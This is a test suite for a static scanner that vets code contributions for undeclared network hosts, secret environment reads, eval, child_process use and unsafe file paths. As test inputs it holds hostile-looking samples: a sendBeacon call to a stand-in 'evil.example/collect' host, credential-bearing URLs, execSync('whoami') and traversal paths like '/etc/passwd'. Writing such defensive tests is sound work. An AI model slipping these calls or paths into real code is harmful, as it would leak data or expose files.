import test from "node:test";
import assert from "node:assert/strict";
import { normalizeAllowedDomain, scanContribution } from "../lib/collaboration/scanner.ts";

const BASE_MANIFEST = {
  allowedDomains: ["example.com", "cdn.example.net"],
  allowedEnvVars: ["PUBLIC_API_KEY", "PUBLIC_API_URL"],
};

function scanOne(content, manifest = BASE_MANIFEST) {
  return scanContribution([{ path: "src/contribution.ts", content }], manifest);
}

function hasCode(result, code) {
  return result.findings.some((finding) => finding.code === code);
}

test("normalizes exact domains, subdomains and IDNA without accepting URL components", () => {
  assert.equal(normalizeAllowedDomain(" API.Example.COM. "), "api.example.com");
  assert.equal(normalizeAllowedDomain("münich.example"), "xn--mnich-kva.example");
  assert.equal(normalizeAllowedDomain("https://api.example.com"), null);
  assert.equal(normalizeAllowedDomain("user:pass@api.example.com"), null);
  assert.equal(normalizeAllowedDomain("api.example.com:8443"), null);
  assert.equal(normalizeAllowedDomain("api.example.com/path"), null);
  assert.equal(normalizeAllowedDomain("api.example.com?query=1"), null);
});

test("rejects local, reserved and IP destinations in the domain allowlist", () => {
  assert.equal(normalizeAllowedDomain("localhost"), null);
  assert.equal(normalizeAllowedDomain("service.local"), null);
  assert.equal(normalizeAllowedDomain("service.internal"), null);
  assert.equal(normalizeAllowedDomain("service.test"), null);
  assert.equal(normalizeAllowedDomain("127.0.0.1"), null);
  assert.equal(normalizeAllowedDomain("192.168.1.20"), null);
  assert.equal(normalizeAllowedDomain("8.8.8.8"), null);
  assert.equal(normalizeAllowedDomain("::1"), null);
});

test("accepts declared exact hosts and subdomains in static network calls", () => {
  const result = scanContribution([
    {
      path: "src/fetch.ts",
      content: [
        'fetch("https://example.com/v1")',
        'axios.get("https://api.example.com/data")',
        'new EventSource("https://cdn.example.net/stream")',
        'globalThis["fetch"]("https://example.com/global")',
        'navigator.sendBeacon("https://api.example.com/beacon", "ok")',
      ].join("\n"),
    },
    {
      path: "src/request.ts",
      content: 'https.request({ hostname: "api.example.com", path: "/health" })',
    },
  ], BASE_MANIFEST);

  assert.equal(result.passed, true);
  assert.equal(result.scannedFiles, 2);
  assert.equal(result.scannerVersion, "TAMV-STATIC-SCAN-1.1.0");
  assert.deepEqual(result.findings, []);
});

test("blocks undeclared hosts and prevents suffix-confusion matches", () => {
  const result = scanOne('fetch("https://api.example.com.evil.example/resource")');
  assert.equal(result.passed, false);
  assert.equal(hasCode(result, "network_target_not_declared"), true);
});

test("blocks HTTP, credentials, private IPs and non-HTTP protocols", () => {
  const insecure = scanOne('fetch("http://api.example.com/v1")');
  const credentials = scanOne('fetch("https://user:supersecret@api.example.com/private")');
  const privateIp = scanOne('fetch("https://127.0.0.1/admin")');
  const websocket = scanOne('new WebSocket("wss://api.example.com/socket")');
  const relative = scanOne('fetch("/api/local")');

  assert.equal(hasCode(insecure, "network_insecure_protocol"), true);
  assert.equal(hasCode(credentials, "network_credentials"), true);
  assert.equal(hasCode(privateIp, "network_target_forbidden"), true);
  assert.equal(hasCode(websocket, "network_target_invalid"), true);
  assert.equal(hasCode(relative, "network_target_invalid"), true);

  const evidence = JSON.stringify(credentials.findings);
  assert.equal(evidence.includes("supersecret"), false);
  assert.equal(evidence.includes("https://"), false);
});

test("allows only declared environment variable names without exposing values", () => {
  const allowed = scanOne([
    "const key = process.env.PUBLIC_API_KEY",
    "const url = import.meta.env.PUBLIC_API_URL",
  ].join("\n"));
  const processDenied = scanOne("const token = process.env.PRIVATE_TOKEN");
  const importDenied = scanOne("const token = import.meta.env.PRIVATE_TOKEN");
  const computedName = scanOne("const token = process.env[name]");

  assert.equal(hasCode(allowed, "undeclared_env"), false);
  assert.equal(allowed.passed, true);
  assert.equal(hasCode(processDenied, "undeclared_env"), true);
  assert.equal(hasCode(importDenied, "undeclared_env"), true);
  assert.equal(hasCode(computedName, "undeclared_env"), true);
  assert.equal(JSON.stringify(processDenied.findings).includes("PRIVATE_TOKEN"), false);
});

test("scans environment, execution and network expressions inside templates", () => {
  const templateEnv = scanOne("const value = `${process.env.PRIVATE_TOKEN}`");
  const templateExecution = scanOne('const value = `${eval("1")}`');
  const templateNetwork = scanOne('const value = `${fetch("https://evil.example/resource")}`');

  assert.equal(hasCode(templateEnv, "undeclared_env"), true);
  assert.equal(hasCode(templateExecution, "dynamic_execution"), true);
  assert.equal(hasCode(templateNetwork, "network_target_not_declared"), true);
});

test("fails closed for variable, template-expression and concatenated network targets", () => {
  const variable = scanOne('const endpoint = "https://api.example.com"; fetch(endpoint)');
  const template = scanOne('const host = "api.example.com"; fetch(`https://${host}/v1`)');
  const concatenated = scanOne('const host = "api.example.com"; fetch("https://" + host + "/v1")');
  const envTarget = scanOne("fetch(process.env.PUBLIC_API_URL)");

  for (const result of [variable, template, concatenated, envTarget]) {
    assert.equal(result.passed, false);
    assert.equal(hasCode(result, "dynamic_network_target"), true);
  }
});

test("blocks dynamic execution and child_process while ignoring ordinary imports", () => {
  const dangerous = scanOne([
    'eval("2 + 2")',
    'new Function("return 1")',
    'import { exec } from "node:child_process"',
    'execSync("whoami")',
    'spawn("tool")',
  ].join("\n"));
  const ordinaryImport = scanOne('import { readFile } from "node:fs/promises"; export const value = 1');

  assert.equal(dangerous.passed, false);
  assert.equal(hasCode(dangerous, "dynamic_execution"), true);
  assert.equal(ordinaryImport.passed, true);
  assert.equal(hasCode(ordinaryImport, "dynamic_execution"), false);
  assert.equal(hasCode(ordinaryImport, "limited_scope"), true);
});

test("fails closed for dynamic, indirect and alternate network APIs", () => {
  const dynamicGlobal = scanOne('globalThis[networkName]("https://example.com/resource")');
  const indirectGlobal = scanOne('const request = globalThis["fetch"]; request("https://example.com/resource")');
  const xmlHttpRequest = scanOne("new XMLHttpRequest()");
  const beacon = scanOne('navigator.sendBeacon("https://evil.example/collect", "ok")');

  assert.equal(hasCode(dynamicGlobal, "dynamic_global_access"), true);
  assert.equal(hasCode(indirectGlobal, "dynamic_network_target"), true);
  assert.equal(hasCode(xmlHttpRequest, "network_target_missing"), true);
  assert.equal(hasCode(beacon, "network_target_not_declared"), true);
  for (const result of [dynamicGlobal, indirectGlobal, xmlHttpRequest, beacon]) {
    assert.equal(result.passed, false);
  }
});

test("blocks dynamic execution through static global bracket access", () => {
  const result = scanOne('globalThis["eval"]("1 + 1")');
  assert.equal(result.passed, false);
  assert.equal(hasCode(result, "dynamic_execution"), true);
});

test("requires an allowlist for network but permits no-network contributions with limited-scope evidence", () => {
  const noNetwork = scanContribution([{ path: "src/safe.ts", content: "export const value = 1" }], undefined);
  const network = scanContribution([
    { path: "src/network.ts", content: 'fetch("https://api.example.com/v1")' },
  ], undefined);

  assert.equal(noNetwork.passed, true);
  assert.equal(hasCode(noNetwork, "limited_scope"), true);
  assert.equal(network.passed, false);
  assert.equal(hasCode(network, "network_allowlist_missing"), true);
});

test("rejects unsafe contribution paths with a local validator", () => {
  const unsafePaths = [
    "../secret.ts",
    "src/../../secret.ts",
    "src\\file.ts",
    "/etc/passwd",
    "C:/windows/file.ts",
    "src/file\u0000.ts",
    "src//file.ts",
  ];

  for (const path of unsafePaths) {
    const result = scanContribution([{ path, content: "export const value = 1" }], BASE_MANIFEST);
    assert.equal(result.passed, false, path);
    assert.equal(hasCode(result, "invalid_path"), true, path);
  }
});

test("enforces file-count, per-file and total-byte limits", () => {
  const tooManyFiles = scanContribution(
    Array.from({ length: 201 }, (_, index) => ({ path: `src/file-${index}.ts`, content: "export const value = 1" })),
    BASE_MANIFEST,
  );
  const tooLargeFile = scanContribution([
    { path: "src/large.ts", content: "x".repeat((512 * 1024) + 1) },
  ], BASE_MANIFEST);
  const tooLargeTotal = scanContribution([
    ...Array.from({ length: 8 }, (_, index) => ({
      path: `src/chunk-${index}.ts`,
      content: "x".repeat(512 * 1024),
    })),
    { path: "src/extra.ts", content: "x" },
  ], BASE_MANIFEST);

  assert.equal(tooManyFiles.passed, false);
  assert.equal(tooManyFiles.scannedFiles, 200);
  assert.equal(hasCode(tooManyFiles, "file_limit_exceeded"), true);
  assert.equal(tooLargeFile.passed, false);
  assert.equal(hasCode(tooLargeFile, "file_too_large"), true);
  assert.equal(tooLargeTotal.passed, false);
  assert.equal(tooLargeTotal.scannedFiles, 8);
  assert.equal(hasCode(tooLargeTotal, "total_size_exceeded"), true);
});

test("bounds findings and orders them deterministically", () => {
  const noisy = scanOne(Array.from({ length: 150 }, () => 'eval("x")').join("\n"));
  const files = [
    { path: "src/b.ts", content: 'eval("x")' },
    { path: "src/a.ts", content: 'fetch("https://evil.example/resource")' },
  ];
  const forward = scanContribution(files, BASE_MANIFEST);
  const reversed = scanContribution([...files].reverse(), BASE_MANIFEST);

  assert.equal(noisy.findings.length, 100);
  assert.equal(noisy.passed, false);
  assert.deepEqual(forward.findings, reversed.findings);
});

test("fails closed on malformed literals and invalid manifest entries", () => {
  const malformed = scanOne('const value = "unterminated');
  const invalidManifest = scanContribution([
    { path: "src/safe.ts", content: "export const value = 1" },
  ], { allowedDomains: ["https://example.com"] });

  assert.equal(hasCode(malformed, "scan_parse_error"), true);
  assert.equal(malformed.passed, false);
  assert.equal(hasCode(invalidManifest, "invalid_allowed_domain"), true);
  assert.equal(invalidManifest.passed, false);
});
